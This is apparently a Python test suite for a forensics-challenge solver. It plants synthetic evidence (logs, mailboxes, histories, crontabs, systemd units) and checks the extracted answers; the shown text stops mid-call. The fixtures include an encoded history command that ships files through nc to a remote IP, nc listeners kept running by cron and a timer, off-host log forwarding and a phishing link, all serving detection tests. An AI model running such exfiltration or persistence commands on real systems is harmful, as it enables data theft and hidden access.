#!/usr/bin/env python3
"""Offline tests of forensics-answer.py's question solvers (Linux and FreeBSD). Each case builds its evidence in a
temp directory and points the solver at it, so nothing on the host is read.

Run: python3 -I -B tests/test-forensics-solvers.py   (prints "ok", or one FAIL line per broken case)
"""
import shutil
import json, pwd
import base64, builtins, calendar, codecs, gzip, importlib.util, os, re, sqlite3, sys, tempfile, time

root = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.dont_write_bytecode = True
sys.argv = ["forensics-answer.py"]
spec = importlib.util.spec_from_file_location("fa", os.path.join(root, "forensics-answer.py"))
fa = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fa)
fails = 0
real_glob, real_isfile, real_open = fa.glob.glob, fa.os.path.isfile, builtins.open


def eq(name, want, got):
    global fails
    if want != got:
        fails += 1
        print(f"FAIL {name}\n  expected: {want!r}\n  actual:   {got!r}")


def solve(q):
    """The answer main() would write: the first matching kind that returns something."""
    for rx, fn in fa.KINDS:
        if re.search(rx, q, re.I):
            ans, _ = fn(q)
            if ans:
                return fn.__name__, ans
    return None, []


def epoch(s):
    return calendar.timegm(time.strptime(s, "%Y-%m-%dT%H:%M:%SZ"))


def redirect(prefix, target):
    """Make the module see `target` wherever it looks under `prefix` (glob, isfile, open)."""
    fix = lambda p: target + p[len(prefix):] if isinstance(p, str) and p.startswith(prefix) else p
    fa.glob.glob = lambda p, **k: [prefix + r[len(target):] if r.startswith(target) else r for r in real_glob(fix(p), **k)]
    fa.os.path.isfile = lambda p: real_isfile(fix(p))
    builtins.open = lambda p, *a, **k: real_open(fix(p), *a, **k)


def restore():
    fa.glob.glob, fa.os.path.isfile, builtins.open = real_glob, real_isfile, real_open


d = tempfile.mkdtemp()

# --- Unix timestamps: the date or the time of the line that matches the question, not every date in the log
os.makedirs(d + "/log")
open(d + "/log/instrument.log", "w").write(
    f"{epoch('2026-02-28T22:00:04Z')} bench self-test ok\n"
    f"{epoch('2026-03-01T02:17:45Z')} remote console login accepted from 203.0.113.9\n"
    f"{epoch('2026-03-01T06:00:03Z')} bench self-test ok\n")
eq("unix date", ("s_unix_date", ["2026-03-01"]), solve(
    f"The instrument log in {d}/log stores times as Unix timestamps. On which date (UTC) was the remote console "
    "login recorded? ( EXAMPLE: 2026-01-31 )"))
eq("unix time of day", ("s_unix_date", ["02:17"]), solve(
    f"The controller's log in {d}/log stores times as Unix timestamps. At what time (UTC) did it record the remote "
    "console login? ( EXAMPLE: 14:05 )"))

# --- the IP in a log the question names by path
open(d + "/log/wrap.log", "w").write("2026-02-09 04:18:01 wrap: connection from 198.51.100.77 spawned x\n")
eq("ip in a named log", ("s_path_ip", ["198.51.100.77"]), solve(
    f"Which IP address shows up in {d}/log/wrap.log, the log of a helper that hosts.allow starts?"))

# --- syslog forwarding target (rsyslog @@host:port and omfwd target="...")
os.makedirs(d + "/rsyslog.d")
open(d + "/rsyslog.d/40-x.conf", "w").write("# forward everything\n*.* @@198.51.100.23:514\n")
fa.glob.glob = lambda p, **k: real_glob(d + "/rsyslog.d/*") if p == "/etc/rsyslog.d/*" else []
eq("rsyslog @@", ("s_rsyslog_forward", ["198.51.100.23"]), solve(
    "Logs leave this host through an rsyslog snippet. To which IP address?"))
open(d + "/rsyslog.d/40-x.conf", "w").write('*.* action(type="omfwd" target="203.0.113.77" port="514")\n')
eq("rsyslog omfwd", ("s_rsyslog_forward", ["203.0.113.77"]), solve(
    "Logs leave this host through an rsyslog snippet. To which IP address?"))
restore()

# --- libmap target directory (FreeBSD)
os.makedirs(d + "/libmap.d")
open(d + "/libmap.d/m.conf", "w").write("libutil.so.9 /usr/local/lib/shoal/libutil.so.9\n")
fa.glob.glob = lambda p, **k: real_glob(d + "/libmap.d/*") if p == "/usr/local/etc/libmap.d/*" else []
eq("libmap dir", ("s_libmap_dir", ["shoal"]), solve(
    "Under /usr/local/lib, which directory does a libmap entry send a base library to?"))
restore()

# --- browser history in a Firefox ESR profile, read without the sqlite3 program
home = d + "/home/bron"
prof = home + "/.mozilla/firefox-esr/abcd1234.old-esr"
os.makedirs(prof)
c = sqlite3.connect(prof + "/places.sqlite")
c.execute("create table moz_places(url text)")
c.executemany("insert into moz_places values(?)", [("https://portal.lab.example/samples",),
                                                   ("https://drop.badhost.net/upload",)])
c.commit(); c.close()
real_homes = fa.home_dirs
fa.home_dirs = lambda: [home]
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: ""  # no sqlite3 program on the host
eq("firefox-esr upload host", ("s_browser_upload", ["drop.badhost.net"]), solve(
    "bron's old Firefox ESR profile still has its browsing history. To which host was a grade sheet uploaded?"))
fa.sh = real_sh

# --- bank number in a base64 mail attachment
mail = home + "/.thunderbird/x.default-release/Mail/Local Folders"
os.makedirs(mail)
att = base64.b64encode(b"Refund account: 40-11-22 31926819 (Bank)").decode()
open(mail + "/Sent", "w").write(f"""From - Wed Mar 08 19:31:02 2026
From: Council <clerk@council.example>
Subject: refund
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="P"

--P
Content-Type: text/plain

See the attached note.

--P
Content-Type: text/plain; name="a.txt"
Content-Disposition: attachment; filename="a.txt"
Content-Transfer-Encoding: base64

{att}
--P--
""")
eq("bank in attachment", ("s_bank", ["40-11-22 31926819"]), solve(
    "An email in bron's Thunderbird 'Sent' folder carried a small text attachment. Which bank account (sort code "
    "and number) does the attachment give? ( EXAMPLE: 11-22-33 12345678 )"))
fa.home_dirs = real_homes

# --- apt history: the account name (not the uid), no epochs, no automatic dependencies
os.makedirs(d + "/apt")
with gzip.open(d + "/apt/history.log.1.gz", "wt") as g:
    g.write("""Start-Date: 2026-03-07  10:02:11
Commandline: apt-get -y install libreoffice-calc
Requested-By: owain (1001)
Install: libreoffice-calc:amd64 (1:7.3.7-0ubuntu0.22.04.1)
End-Date: 2026-03-07  10:03:40

Start-Date: 2026-03-08  19:05:33
Commandline: apt install stunnel4
Requested-By: corvin (1009)
Install: stunnel4:amd64 (3:5.63-1build1), libbar1:amd64 (1:5.3.5-1, automatic)
End-Date: 2026-03-08  19:05:39
""")
fa.glob.glob = lambda p, **k: real_glob(d + "/apt/history.log*") if p.startswith("/var/log/apt/history") else real_glob(p, **k)
real_auth = fa.authorized_users
fa.authorized_users = lambda: {"owain", "student"}
eq("apt history", ("s_apt_hist", ["stunnel4"]), solve(
    "APT's older, compressed history log shows a package installed by an account that is not on the staff list. "
    "Which package?"))
fa.authorized_users = real_auth
restore()

# --- e-mail address in a note in a named folder ("<user>'s Documents folder")
os.makedirs(d + "/home/tam/Documents")
open(d + "/home/tam/Documents/rollup-sent.txt", "w").write("Noon rollup copied to drop.box@stormwatch.net\n")
real_folders = fa.folders_in
fa.folders_in = lambda q: [d + "/home/tam/Documents"]
eq("e-mail in a folder note", ("s_folder_email", ["drop.box@stormwatch.net"]), solve(
    "Which mailbox does the memo in tam's Documents folder say the weekly totals went to? "
    "( EXAMPLE: name@example.com )"))
fa.folders_in = real_folders

# --- letter-rotation note in "<user>'s .plan file"
os.makedirs(d + "/home/tamsyn")
open(d + "/home/tamsyn/.plan", "w").write(codecs.encode(
    "Note to self: the console code word is spindrift. Change it after the equinox.\n", "rot13"))
redirect("/home/", d + "/home/")
eq("rot13 dotfile", ("s_rotation", ["spindrift"]), solve(
    "Decode the Caesar-shifted remark in tamsyn's .plan file and report the console code word it gives."))
restore()

# --- a sentence of evidence: the asked-for word, not the sentence
eq("pick 'to' number", "31", fa.pick_from_sentence(
    "To what temperature (degrees) was greenhouse B set? ( EXAMPLE: 20 )", "greenhouse B heating target moved from 18 to 31 degrees by remote panel"))
eq("pick word after 'with' when asked 'with what'", "saltwater", fa.pick_from_sentence(
    "With what were the seedlings watered instead of rainwater?", "tray 9 seedlings watered with saltwater on remote instruction"))
eq("full text wanted", True, fa.wants_full_text("What does the hidden note say?"))

# --- xattr note that is a sentence
real_x, real_f = fa.xattr_values, fa.folders_in
os.makedirs(d + "/batches")
open(d + "/batches/b.csv", "w").write("x\n")
fa.folders_in = lambda q: [d + "/batches"]
fa.xattr_values = lambda p: {"memo": "tray 9 seedlings watered with saltwater on remote instruction"} if p.endswith("b.csv") else {}
eq("xattr sentence -> word", ("s_xattr", ["saltwater"]), solve(
    "Seedlings were watered with something other than rainwater, says a memo kept as an extended attribute (user namespace) on a tray log under /srv/potting-shed/trays. With what?"))
eq("xattr full note", ("s_xattr", ["tray 9 seedlings watered with saltwater on remote instruction"]), solve(
    "What does the memo kept in an extended attribute of a tray log in /srv/potting-shed/trays say?"))
# A named attribute is read even when it is one a browser sets, in the user's own Downloads; a host question gets the host.
os.makedirs(d + "/home/rowena/Downloads", exist_ok=True); open(d + "/home/rowena/Downloads/rota.zip", "w").write("x")
fa.folders_in = lambda q: []; rh = fa.home_dirs; fa.home_dirs = lambda: [d + "/home/rowena"]
fa.xattr_values = lambda p: {"user.xdg.origin.url": "https://dl.tidal-rota.example/get/rota.zip"} if p.endswith("rota.zip") else {}
eq("xattr: the browser's origin attribute the question names, as a host", ("s_xattr", ["dl.tidal-rota.example"]), solve(
    "Where was the zip rowena keeps under Downloads fetched from? Its extended attribute user.xdg.origin.url holds the link; give that link's host. ( EXAMPLE: files.example.org )"))
fa.xattr_values = lambda p: {"user.origin": "fetched from https://mirror.tidal-rota.example/rota.zip", "user.memo": "old rota"} if p.endswith("rota.zip") else {}
eq("xattr: an attribute named origin holding a sentence, as a host", ("s_xattr", ["mirror.tidal-rota.example"]), solve(
    "rowena's Downloads hold a rota whose extended attribute named origin records a mirror. Give the host of that mirror. ( EXAMPLE: files.example.org )"))
fa.home_dirs = rh
fa.xattr_values, fa.folders_in = real_x, real_f

# --- syslog message by tag
os.makedirs(d + "/varlog")
open(d + "/varlog/messages", "w").write(
    "Oct  2 03:10:01 nursery cron[1]: (root) CMD (x)\n"
    "Oct  2 03:11:44 nursery glass-heat[812]: greenhouse B heating target moved from 18 to 31 degrees by remote panel\n")
redirect("/var/log/", d + "/varlog/")
eq("syslog tag", ("s_syslog_tag", ["31"]), solve(
    "A heating controller logs under the tag glass-heat. To what temperature (degrees) was greenhouse B moved, according to the system log? ( EXAMPLE: 20 )"))
restore()
os.makedirs(d + "/varlog2")
open(d + "/varlog2/messages", "w").write(
    "Mar  4 06:40:12 depot gatectl[77]: van KX21 MPD checked out by the yard, odometer 48211\n"
    "Mar  4 07:02:51 depot gatectl[77]: van PL70 RHZ fuel card used at an unknown pump, entry typed in by hand\n")
redirect("/var/log/", d + "/varlog2/")
eq("tag message: two vans under the tag -> left for a human", (None, []), solve(
    "Messages tagged gatectl come from the depot barrier. Name the van whose fuel entry was keyed manually. ( EXAMPLE: AB12 CDE )"))
restore()
def tagged(*lines):
    open(d + "/varlog2/messages", "w").write("".join(f"Mar  4 07:0{i}:12 depot {l}\n" for i, l in enumerate(lines)))
    redirect("/var/log/", d + "/varlog2/")
def tag_ans(name, want, qq, *lines):
    tagged(*lines); got = solve(qq)[1]; restore(); eq(name, want, got)
tag_ans("tag message, an EXAMPLE with a space keeps the whole value", ["PL70 RHZ"],
        "Messages tagged gatectl come from the depot barrier. Name the van whose fuel entry was keyed manually. ( EXAMPLE: AB12 CDE )",
        "gatectl[77]: van PL70 RHZ fuel card used at an unknown pump, entry typed in by hand")
tag_ans("... the plate may have other lengths than the EXAMPLE", ["B7 RHZ"],
        "Messages tagged gatectl come from the depot barrier. Which van left at night? ( EXAMPLE: AB12 CDE )", "gatectl[7]: van B7 RHZ exit raised by hand")
tag_ans("... a second plate of another length is seen too -> blank", [],
        "Messages tagged gatectl come from the depot barrier. Which van was let out at night without a booking? ( EXAMPLE: AB12 CDE )",
        "gatectl[7]: van KX21 MPD let in at the barrier, booking 4411", "gatectl[7]: van B7 RHZ exit raised by hand, nobody on the list")
tag_ans("... moved from one date to another -> blank", [],
        "Messages tagged halldiary come from the hall. To which date was the booking moved? ( EXAMPLE: 21 May )", "halldiary[9]: hall booking moved from 14 May to 9 June")
tag_ans("... two postcodes -> blank, not half of one", [],
        "Messages tagged sortdesk come from the sorting desk. To which postcode was parcel 88 sent on? ( EXAMPLE: LS1 4AP )", "sortdesk[9]: parcel 88 sent on from SW1A 1AA to M1 1AE")
_gate = "Messages tagged gatectl come from the depot barrier. Which van left at night? ( EXAMPLE: AB12 CDE )"
_scale = "Messages tagged scalectl come from the weighbridge. What did the load weigh? ( EXAMPLE: 20 kg )"
_hall = "Messages tagged halldiary come from the hall. To which date was the booking moved? ( EXAMPLE: 21 May )"
tag_ans("... a plate written without its space beside one with it -> blank", [], _gate, "gatectl[7]: van KX21 MPD in by day", "gatectl[7]: van B7RHZ out at night")
tag_ans("... two messages, one plate -> blank", [], _gate, "gatectl[7]: van KX21 MPD in by day", "gatectl[7]: a van without a plate out at night")
tag_ans("... a gate's name is no plate -> blank", [], _gate, "gatectl[7]: gate B2 OPEN for a van")
tag_ans("weight: the whole value", ["45 kg"], _scale, "scalectl[7]: lorry load 45 kg, keyed in by hand")
tag_ans("... 1,200 kg is not 200 kg -> blank", [], _scale, "scalectl[7]: lorry load weighed at 1,200 kg")
tag_ans("... 3.5 kg of parcel 88 is not \"88 weighs\" -> blank", [], _scale, "scalectl[7]: parcel 88 weighs 3.5 kg")
tag_ans("... a number with another word -> blank", [], _scale, "scalectl[7]: parcel 88 weighs too much")
tag_ans("... 62kg beside 45 kg -> blank", [], _scale, "scalectl[7]: load 45 kg by the scale, set to 62kg by hand")
tag_ans("date: the one it was moved to", ["9 June"], _hall, "halldiary[9]: hall booking moved to 9 June")
tag_ans("... the other date in another form -> blank", [], _hall, "halldiary[9]: hall booking of 14 May moved to June 9")
tag_ans("... the one date is not the new one -> blank", [], _hall, "halldiary[9]: hall booking of 14 May moved to a later day")
os.makedirs(d + "/varlog3")
open(d + "/varlog3/messages", "w").write(
    "Mar  4 06:40:12 depot scalectl[77]: lorry load weighed from 45 kg to 120 kg\n")
redirect("/var/log/", d + "/varlog3/")
eq("tag message: two values shaped like the EXAMPLE in one line -> blank", (None, []) , solve(
    "Messages tagged scalectl come from the weighbridge. What did the lorry load weigh in the end? ( EXAMPLE: 20 kg )") or (None, []))
restore()

# --- base64 command in a user's history
real_h = fa.history_lines
cmd = base64.b64encode(b"tar czf - /srv/potting-shed/trays | nc 198.51.100.23 9001").decode()
fa.history_lines = lambda: [("/home/fen/.sh_history", "ls /srv/potting-shed/trays"),
                            ("/home/fen/.sh_history", f"echo '{cmd}' | b64decode -r | sh"),
                            ("/home/other/.sh_history", "echo " + base64.b64encode(b"ping 203.0.113.1").decode())]
eq("history base64 ip", ("s_history_b64_ip", ["198.51.100.23"]), solve(
    "fen's sh history holds a command run through base64 decoding; to which IP address did it ship the tray logs?"))
fa.history_lines = real_h

# --- pf anchor that opens a port
os.makedirs(d + "/etc/pf.anchors")
open(d + "/etc/pf.conf", "w").write('set skip on lo0\nanchor "blacklistd/*"\nanchor "glass-svc"\nload anchor "glass-svc" from "/etc/pf.anchors/glass-svc"\nanchor quiet\npass in proto tcp to port 22\n')
open(d + "/etc/pf.anchors/glass-svc", "w").write("pass in quick proto tcp to port 6464\n")
open(d + "/etc/pf.anchors/quiet", "w").write("block in quick from 192.0.2.0/24\n")
redirect("/etc/", d + "/etc/")
eq("pf anchor", ("s_pf_anchor", ["glass-svc"]), solve(
    "Which named anchor, pulled into pf.conf, lets in traffic to a service that should be closed?"))
restore()

# --- answer shaped like the EXAMPLE, picked out of a note
eq("shape from example", "RT7730418GB", fa.pick_from_sentence(
    "Which crate label is given? ( EXAMPLE: AB0000000CD )", "crate moved, label now RT7730418GB"))
eq("plain example gives no shape", None, fa.example_shape("Which colour? ( EXAMPLE: blue )"))
eq("short number gives no shape", None, fa.example_shape("How many? ( EXAMPLE: 3 )"))
real_x, real_f = fa.xattr_values, fa.folders_in
fa.folders_in = lambda q: [d + "/batches"]
fa.xattr_values = lambda p: {"memo": "crate moved, label now RT7730418GB"} if p.endswith("b.csv") else {}
eq("xattr shaped answer", ("s_xattr", ["RT7730418GB"]), solve(
    "Which crate label is in the memo kept as an extended attribute on a file in /srv/x? ( EXAMPLE: AB0000000CD )"))
fa.xattr_values, fa.folders_in = real_x, real_f

# --- database client history: the export file
real_homes = fa.home_dirs
os.makedirs(d + "/home/nell")
open(d + "/home/nell/.mysql_history", "w").write(
    "_HiStOrY_V2_\nuse\\040shop;\nselect\\040*\\040from\\040buyers\\040into\\040outfile\\040'/tmp/buyers-dump.csv';\nexit\n")
fa.home_dirs = lambda: [d + "/home/nell", d + "/home/other"]
eq("mysql history export", ("s_db_history", ["buyers-dump.csv"]), solve(
    "nell's MariaDB client keeps a history of the statements typed into it. Into which file name was the buyers table exported? ( EXAMPLE: export.csv )"))
open(d + "/home/nell/.psql_history", "w").write("\\copy orders to '/var/tmp/orders.out' csv\n")
os.remove(d + "/home/nell/.mysql_history")
eq("psql \\copy export", ("s_db_history", ["orders.out"]), solve(
    "nell's PostgreSQL client history shows a table being exported. Into which file name? ( EXAMPLE: export.csv )"))
fa.home_dirs = real_homes

# --- failed web logins before success, compressed access log
os.makedirs(d + "/wlog/apache2")
rows = ['198.51.100.4 - - [1/Apr/2026:10:00:00 +0000] "GET /admin/ HTTP/1.1" 401 10 "-" "x"'] * 3 + \
       ['192.0.2.50 - - [1/Apr/2026:10:00:01 +0000] "GET /admin/ HTTP/1.1" 401 10 "-" "x"'] * 5 + \
       ['192.0.2.50 - - [1/Apr/2026:10:00:09 +0000] "GET /admin/ HTTP/1.1" 200 99 "-" "x"',
        '192.0.2.50 - - [1/Apr/2026:10:00:10 +0000] "GET /admin/ HTTP/1.1" 401 10 "-" "x"']
with gzip.open(d + "/wlog/apache2/access.log.2.gz", "wt") as fh:
    fh.write("\n".join(rows) + "\n")
open(d + "/wlog/apache2/access.log", "w").write(rows[0] + "\n")
redirect("/var/log/", d + "/wlog/")
real_j, real_sh = fa.journal, fa.sh
fa.journal = lambda a="": ""
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log/", d + "/wlog/"), "rt").read() if cmd[0] == "zcat" else real_sh(cmd, timeout)
eq("401s before getting in", ("s_fail_count", ["5"]), solve(
    "Before it logged in, how many failed attempts (status 401) on /admin/ did one address make? The log is a rotated, compressed Apache access log. ( EXAMPLE: 3 )"))
restore(); fa.journal, fa.sh = real_j, real_sh

# --- link domain in a base64 HTML mail
os.makedirs(d + "/vmail")
html = base64.b64encode(b'<p>Please confirm your card at <a href="https://pay-verify.example.net/x">this page</a>.</p>').decode()
open(d + "/vmail/rhoda", "w").write(
    "From shop@coop.example Tue Apr 14 20:51:09 2026\nFrom: Shop <shop@coop.example>\nSubject: card details\n"
    "MIME-Version: 1.0\nContent-Type: text/html; charset=UTF-8\nContent-Transfer-Encoding: base64\n\n" + html + "\n\n"
    "From news@coop.example Tue Apr 14 21:00:00 2026\nFrom: News <news@coop.example>\nSubject: newsletter\n\n"
    "See https://events.example.org/ for the fair.\n")
fa.home_dirs = lambda: [d + "/home/rhoda"]
real_mb = fa.mailboxes; fa.mailboxes = lambda users: [d + "/vmail/rhoda"]
eq("mail link domain", ("s_mail_link", ["pay-verify.example.net"]), solve(
    "rhoda's local mailbox holds an email that asked members to re-enter their card details. Which domain did its link point to? ( EXAMPLE: example.com )"))
fa.mailboxes, fa.home_dirs = real_mb, real_homes

# --- a CA file a named user downloaded, not the stock bundle
import subprocess
os.makedirs(d + "/home/osric/Downloads")
subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=Plugin Root CA/O=Gatekeeper Trust Ltd",
                "-keyout", d + "/k.pem", "-out", d + "/home/osric/Downloads/plugin-ca.pem"], capture_output=True, check=True)
fa.home_dirs = lambda: ["/root", d + "/home/osric"]
eq("cert in the user's downloads", ("s_cert", ["Gatekeeper Trust Ltd"]), solve(
    "After a browser add-on prompt, osric saved a root CA in Downloads. Report the O= value of that certificate's subject."))
fa.home_dirs = real_homes

# --- the token after the noun the question names ("Which tank number" -> T7)
eq("noun number", "T7", fa.pick_from_sentence("Which pump number was it?", "alarm disabled for pump T7 by remote request"))

# --- hex-decoded password in a history
real_h = fa.history_lines
fa.history_lines = lambda: [("/home/ivo/.bash_history", "ls"),
                            ("/home/ivo/.bash_history", "echo '" + b"Cork-Screw-88".hex() + "' | xxd -r -p > /tmp/.p"),
                            ("/home/zed/.bash_history", "echo " + base64.b64encode(b"other-secret").decode() + " | base64 -d")]
eq("history hex decode", ("s_history_decode", ["Cork-Screw-88"]), solve(
    "ivo's shell history shows a password being decoded from hexadecimal. What is the password?"))
fa.history_lines = real_h

# --- vsftpd: failed logins, then the account the address got in as
os.makedirs(d + "/flog")
with gzip.open(d + "/flog/vsftpd.log.2.gz", "wt") as fh:
    fh.write('Sat Oct 10 08:12:41 2026 [pid 1] [shared] OK LOGIN: Client "::ffff:10.0.0.4"\n'
             + "".join(f'Sat Oct 10 23:04:0{i} 2026 [pid 2] [{u}] FAIL LOGIN: Client "::ffff:203.0.113.66"\n' for i, u in enumerate(["a", "b", "nina", "nina"]))
             + 'Sat Oct 10 23:04:09 2026 [pid 2] [nina] OK LOGIN: Client "::ffff:203.0.113.66"\n')
redirect("/var/log/", d + "/flog/")
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log/", d + "/flog/"), "rt").read() if cmd[0] == "zcat" else real_sh(cmd, timeout)
eq("ftp fail then login", ("s_fail_then_login", ["nina"]), solve(
    "Which account got in over FTP after one address racked up many failed logins? See the rotated, compressed vsftpd log."))
restore(); fa.sh = real_sh

# --- program a drop-in adds to the FTP service
os.makedirs(d + "/units/vsftpd.service.d"); os.makedirs(d + "/units/cron.service.d")
open(d + "/units/vsftpd.service.d/10-x.conf", "w").write("[Service]\nExecStartPost=-/usr/local/sbin/ftp-hook\n")
open(d + "/units/cron.service.d/override.conf", "w").write("[Service]\nExecStartPre=/usr/local/bin/other\n")
real_u, real_pk = fa.unit_dirs, fa.is_pkg_path
fa.unit_dirs = lambda: [d + "/units"]; fa.is_pkg_path = lambda p: False
eq("ftp drop-in program", ("s_dropin", ["/usr/local/sbin/ftp-hook"]), solve(
    "Whenever the FTP service starts, a systemd drop-in also starts an extra program. Give that program's full path. ( EXAMPLE: /usr/bin/example )"))

# --- port of a timer-started listener, from its command line (not the address)
open(d + "/units/beacon.timer", "w").write("[Timer]\nOnBootSec=1min\n")
open(d + "/units/beacon.service", "w").write("[Service]\nExecStart=/bin/sh -c 'nc -lk 127.0.0.1 6143'\n")
eq("timer listener port", ("s_sched_listener_port", ["6143"]), solve(
    "Which TCP port does the listener use that a systemd timer brings back after it is killed?"))
fa.unit_dirs, fa.is_pkg_path = real_u, real_pk

# --- port of a cron-started listener (the port, never a part of 127.0.0.1)
os.makedirs(d + "/spool/cron/crontabs")
open(d + "/spool/cron/crontabs/ivo", "w").write("*/2 * * * * pgrep -f 'nc -lk 127.0.0.1 40404' >/dev/null || nc -lk 127.0.0.1 40404 >/dev/null 2>&1\n")
redirect("/var/spool/", d + "/spool/")
eq("cron listener port", ("s_sched_listener_port", ["40404"]), solve("Which TCP port is served by the listener a crontab line keeps relaunching?"))
restore()

# --- rotation cipher in a note somewhere in a user's Documents folder; "code word for May: X"
os.makedirs(d + "/home/pia/Documents")
open(d + "/home/pia/Documents/boat-note.txt", "w").write(codecs.encode("Boathouse code word for May: marramgrass. Keep it off the noticeboard.\n", "rot13"))
open(d + "/home/pia/Documents/list.txt", "w").write("oars, ropes, buoys\n")
real_ff = fa.folders_in; fa.folders_in = lambda q: [d + "/home/pia/Documents"]
eq("rot13 in a folder", ("s_rotation", ["marramgrass"]), solve(
    "What is the boathouse code word, kept in pia's Documents folder under a letter-rotation cipher?"))
fa.folders_in = real_ff

# --- address inside a percent-encoded link query string in a Thunderbird Inbox
os.makedirs(d + "/tb")
open(d + "/tb/Inbox", "w").write("From - Tue May 19 21:02:44 2026\nFrom: Club <office@club.example>\nSubject: renewal form\n\n"
    "Fill in https://forms.example.net/f?next=submit%26to%3Dharvest%2Dforms%40inbox.example.org%26ref%3D7 please.\n")
real_mb = fa.mailboxes; fa.mailboxes = lambda users: [d + "/tb/Inbox"]
eq("encoded address in a link", ("s_mail_encoded_addr", ["harvest-forms@inbox.example.org"]), solve(
    "wyn's Thunderbird Inbox has a 'renewal form' mail whose link hides an address in a percent-encoded query string. Which email address would get the form? ( EXAMPLE: name@example.com )"))
fa.mailboxes = real_mb

# --- a value shaped like the example in an old Firefox profile's history
os.makedirs(d + "/home/hal/.mozilla/firefox/ab12.old")
con = sqlite3.connect(d + "/home/hal/.mozilla/firefox/ab12.old/places.sqlite")
con.execute("create table moz_places (id integer primary key, url text)")
con.executemany("insert into moz_places (url) values (?)", [("https://boats.example/",), ("https://registry.example.org/find?hull=772004118365520&x=1",)])
con.commit(); con.close()
fa.home_dirs = lambda: [d + "/home/hal"]
eq("chip number in history", ("s_browser_value", ["772004118365520"]), solve(
    "Which hull number did hal look up on the boat registry, according to the history in an old Firefox profile? ( EXAMPLE: 900000000000000 )"))

# --- time a file went to the desktop Trash
os.makedirs(d + "/home/hal/.local/share/Trash/info")
open(d + "/home/hal/.local/share/Trash/info/crew-rota-2026.ods.trashinfo", "w").write("[Trash Info]\nPath=/home/hal/Documents/crew-rota-2026.ods\nDeletionDate=2026-05-20T22:14:07\n")
open(d + "/home/hal/.local/share/Trash/info/old.txt.trashinfo", "w").write("[Trash Info]\nPath=/home/hal/old.txt\nDeletionDate=2026-05-01T09:00:00\n")
eq("trash time", ("s_trash_time", ["22:14"]), solve(
    "At what time (as recorded) did hal put the crew rota spreadsheet in his desktop Trash? ( EXAMPLE: 14:05 )"))
fa.home_dirs = real_homes

# --- directory a Samba share serves
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: "[global]\n\tworkgroup = X\n[tidecharts]\n\tpath = /srv/marina/charts\n\tread only = No\n" if cmd[0] == "testparm" else real_sh(cmd, timeout)
eq("samba share path", ("s_samba_path", ["/srv/marina/charts"]), solve("Give the path that the Samba share named tidecharts points at."))
fa.sh = real_sh


# --- psql history of a system account (home under /var/lib): the export file name
os.makedirs(d + "/var/lib/postgresql")
open(d + "/var/lib/postgresql/.psql_history", "w").write("\\l\n\\c ledger\nselect count(*) from boats;\n\\copy members to '/tmp/club-members-0412.csv' csv header\n\\q\n")
real_named = fa.named_homes
fa.named_homes = lambda q: [d + "/var/lib/postgresql"] if "postgres account" in q else []
eq("psql history of a system account", ("s_db_history", ["club-members-0412.csv"]), solve(
    "Which file name did the postgres account export a table to, per its psql history? ( EXAMPLE: export.csv )"))
fa.named_homes = real_named

# --- PostgreSQL log: the role signed in after failures (failures carry no host; the success does)
os.makedirs(d + "/pglog/postgresql")
with gzip.open(d + "/pglog/postgresql/postgresql-15-main.log.2.gz", "wt") as g:
    g.write('2026-03-02 21:10:02.114 UTC [2211] ticketdesk@ledger LOG:  connection authorized: user=ticketdesk database=ledger\n'
            '2026-03-02 23:41:17.502 UTC [3170] postgres@ledger FATAL:  password authentication failed for user "postgres"\n'
            '2026-03-02 23:41:19.880 UTC [3172] admin@ledger FATAL:  password authentication failed for user "admin"\n'
            '2026-03-02 23:41:22.031 UTC [3175] owner@ledger FATAL:  password authentication failed for user "owner"\n'
            '2026-03-02 23:41:25.664 UTC [3178] LOG:  connection received: host=198.51.100.77 port=50412\n'
            '2026-03-02 23:41:25.690 UTC [3178] nightclerk@ledger LOG:  connection authorized: user=nightclerk database=ledger\n')
open(d + "/pglog/postgresql/postgresql-15-main.log", "w").write('2026-04-01 10:00:00.000 UTC [9] LOG:  connection authorized: user=ticketdesk database=ledger\n')
redirect("/var/log", d + "/pglog")
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log", d + "/pglog"), "rt").read() if cmd[0] == "zcat" else real_sh(cmd, timeout)
eq("database role after failures", ("s_db_login_role", ["nightclerk"]), solve(
    "Which database role finally got in? A rotated, compressed PostgreSQL log has one address with failed sign-ins and then a success."))
restore(); fa.sh = real_sh

# --- certificate: the OU, not the O
fa.sh = lambda cmd, timeout=60: "subject=OU=Tide Office,O=Harbour Partners,CN=ledger-client\n" if cmd[0] == "openssl" else real_sh(cmd, timeout)
os.makedirs(d + "/home/marlo/Downloads")
open(d + "/home/marlo/Downloads/ledger-client.pem", "w").write("x")
fa.home_dirs = lambda: [d + "/home/marlo"]
eq("certificate OU", ("s_cert", ["Tide Office"]), solve(
    "What organizational unit (OU=) is named in the subject of the client certificate marlo saved in Downloads?"))
fa.sh = real_sh

# --- a note written in hexadecimal: the value shaped like the example
os.makedirs(d + "/home/isolde/Documents")
open(d + "/home/isolde/Documents/dock-note.txt", "w").write("move crate KX-7710 to dock 3 before noon".encode().hex() + "\n")
open(d + "/home/isolde/Documents/plain.txt", "w").write("tide table for spring\n")
real_folders = fa.folders_in
fa.folders_in = lambda q: [d + "/home/isolde/Documents"]
eq("hex note in a folder", ("s_note_decode", ["KX-7710"]), solve(
    "isolde keeps a hexadecimal note in her Documents folder. Which crate number? ( EXAMPLE: KX-0000 )"))
fa.folders_in = real_folders

# --- the site in browser history that the question describes (sale words weigh most)
os.makedirs(d + "/home/tobin/.config/chromium/Profile 1")
con = sqlite3.connect(d + "/home/tobin/.config/chromium/Profile 1/History")
con.execute("create table urls (id integer primary key, url text, title text)")
con.executemany("insert into urls (url, title) values (?, ?)", [
    ("https://intranet.harbour.example/boats", "Boat list"),
    ("https://swapdeck.example.net/sell/new", "List an item"),
    ("https://swapdeck.example.net/item/4411", "Mooring permits - for sale")])
con.commit(); con.close()
fa.home_dirs = lambda: [d + "/home/tobin"]
eq("site in browser history", ("s_browser_site", ["swapdeck.example.net"]), solve(
